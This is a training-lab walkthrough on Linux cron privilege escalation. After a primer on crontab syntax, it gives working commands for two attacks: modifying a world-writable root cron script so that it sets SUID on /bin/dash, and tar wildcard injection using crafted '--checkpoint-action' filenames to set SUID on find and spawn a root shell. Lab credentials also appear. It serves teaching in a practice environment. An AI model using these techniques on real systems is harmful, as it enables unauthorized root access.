## **INTRODUCTION**

A **crontab** in Linux is a file that specifies a schedule of tasks to be automatically executed at specified times. They are defined in crontab files and can be executed with different privilege levels, including root.

Crontab is the daemon (background service) that executes scheduled tasks.

If a cron job is running as root and it's insecurely configured, it could be exploited.

### Components of Crontab:

- **Cron daemon (**cron):
    
    - A background service that runs on Linux systems.
        
    - Checks the crontab files and executes the scheduled tasks at the specified times.
        
- **Crontab file**:
    
    - Contains the schedule and commands for cron jobs.
        
    - Each user can have their crontab file.
        
    - The system also has its crontab file for system-wide tasks, typically located at /etc/crontab.
        
- **Cron job**:
    
    - A scheduled task is specified in the crontab file.
        

### **Syntax of Crontab Entries:**

Each line in a crontab file represents a cron job and follows a specific format.

![Crontab in Linux with Examples](https://tecadmin.net/wp-content/uploads/2013/03/crontab-2.png)

@image source [tecadmin](https://tecadmin.net/)

### Special Characters:

1. `*` :
    
    - Represents all possible values for a field. For example, an asterisk (*) means every minute.
        
2. `,` :
    
    - Specifies a list of values. For example, "1,2,3" in the hour field means "1 AM, 2 AM, and 3 AM".
        
3. `-` :
    
    - Specifies a range of values. For example, "1-5" in the day of the week field means "Monday to Friday".
        
4. `/` :
    
    - Specifies step values. For example, "*/5" in the minute field means "every 5 minutes".
        

### System Crontabs and Directories:

- **/etc/crontab**:
    
    - The system-wide crontab file.
        
    - Has an additional field to specify the user under whose account the command will run.
        
- **/etc/cron.d/**:
    
    - Directory where additional system-wide crontab files can be placed.
        
- **/etc/cron.hourly/, /etc/cron.daily/, /etc/cron.weekly/, /etc/cron.monthly/**:
    
    - Directories containing scripts that are executed on an hourly, daily, weekly, or monthly basis.
        

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM that can be used for receiving reverse connections.

Browser-based access is provided via the web service for GUI and ssh service for Webshell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Ubuntu|192.168.125.200|Dean|Dean2024|

For VPN access steps see the Rules section.

## **FILE OVERWRITE**

Let's begin by opening the RDP of the Ubuntu machine.

Open the terminal by going to **Activities** (left tab) and then choose the terminal **icon** below.

Let's see if **Dean** is a normal user using the below command.

```
whoami
sudo su
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/380449a4_simpleuser.png)

We discover that he is not part of the `/etc/sudoers` file which means he cannot use sudo or root privileges.

To enumerate for crontab just put:

```
cat /etc/crontab
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/d5afa8e2_crontab.png)

As we can see from the image above, we get 2 scripts one in bash and the other one in python. Let's go with the Python script, it's executing a script named `clean.py` every 2 minutes. The location of this script is: `/var/script/`.

Let's go there and read the content of the script using the `cat` command.

```
cd /var/script/
ls

cat clean.py
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/701bfad5_pythonscript.png)

The script when it is executed removes everything it has inside the folder `cleanfl` on the directory `/home/Dean/Documents/`

> Note: If you want to see the script in action, create a simple file: touch 1.txt and wait 2 minutes to pass and you will see inside the cleanfl folder the file 1.txt you created will be erased.

Now inside the folder script, do the command:

```
ls -la
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/71347f83_permissions.png)

We can see that the permissions for this script are in our favor. In essence, any user on the system can read, modify, and execute the file!  
  
This means we can modify the script and when the script runs from the crontab automatically it will execute what is contained in the script. This is a major security risk, especially since the script is executed as root via cron.

Let's modify the script to include the below code.

```
nano clean.py
```

```
#!/usr/bin/python3
import os
import sys
try:
   os.system('chmod u+s /bin/dash')
except:
    sys.exit()
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/1e468468_changescript.png)

This will add `suid` access to the `/bin/dash` binary as a normal user can run it and can give root privileges if successfully exploited.

Now, Let's wait 2 minutes and see if the **/bin/dash** will be accessible by us.

We can check the time with the command `date`.

```
ls -la /bin/dash

date
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/7fa516e2_gotsuid.png)

After 2 minutes the script has been run by crontab and has executed our modified script.

We can see that the `s` permission is on `/bin/dash` which means we can access it.

To get root now is so simple. Just running as below:

```
/bin/dash -p

whoami
id
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/4e77e7eb_gotroot.png)

Now you can exit from the shell to continue with the next exploitation steps.

## **TAR WILDCARD INJECTION**

Wildcard injection is a type of attack that exploits wildcard characters (like `*` and `?`) in Unix-based command-line utilities to execute unintended commands.

By crafting filenames that are interpreted as tar command-line options, attackers can execute arbitrary commands with the privileges of the Cron Job (often root).

If we go again to the cron tab we can see that the bash script is located in the **/information** directory. It is run as root every minute.

```
cat /etc/crontab
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/4e1d830b_crontab2.png)

Navigate to `script.sh` location

```
cd /information/

ls

cat script.sh
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/ebb04fd4_scriptbash.png)

From the script, we understand that every minute, it goes to the directory **/var/data,** and it compresses everything it has there, then it saves it on the current directory we are now.

It makes sense since we also see the compressed file **backup.tgz,** which means the script has been executed. The wildcard is at the end of the script, which means we can use wildcard injection.

Let's Navigate and see what is contained in the data folder.

```
cd /var/data

ls -la
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/88517b68_datafolder.png)

A file named `inf1` is owned by root but also has `w` permissions and it is the file that gets compressed by the script that runs every minute from crontab.

In order to exploit wildcard injection we need to follow the steps below:

1st command:

```
echo "chmod u+s /usr/bin/find" > exploit.sh
```

2nd Command:

```
echo "" > "--checkpoint-action=exec=sh exploit.sh"
```

This command creates a file named `--checkpoint-action=exec=sh exploit.sh`. The tar utility has a `--checkpoint-action` option that allows to specify an action to be executed at each checkpoint. This can help us to inject this action into the tar command.

3rd command:

```
echo "" > --checkpoint=1
```

This command creates a file named `--checkpoint=1`. The tar utility's `--checkpoint` option specifies after how many records (blocks) it should perform the checkpoint action. This means we can trigger the execution of the `--checkpoint-action` file.

4th command using tar:

```
tar cf archive.tar *
```

When tar processes the `--checkpoint=1` file, it sets a checkpoint after the first record. When this checkpoint is reached, it executes the command specified in the `--checkpoint-action` file, which is `exploit.sh`. This results in the execution of the `chmod u+s /usr/bin/find` command, granting us root privileges to the **find** command.

Now type the **date** command to see the time. And wait for 1 minute to pass.

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/e1d0f461_explooit.png)

You can check if the **find** binary has SUID permission with the command:

```
ls -al /usr/bin/find
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/a5d8ad4f_check.png)

After 1 minute the crontab has executed the `script.sh` file and the wildcard exploitation has done its job.

Now the binary `/usr/bin/find` has `SUID` permission which gives us the privilege for escalation to root.

To proceed with escalation use the command below:

```
find /usr/bin/ -name find -exec /bin/sh -ip \;

id
hostname
```

![](https://cdn.cyberranges.com/public/user/66741340d90ab0001b6ea175/150e2255_root2.png)

We have managed to successfully exploit using the tar and wildcard method.

## **CONCLUSION**

We have successfully learned how to escalate privileges from the cron jobs in Linux.

Go ahead and answer the questions provided.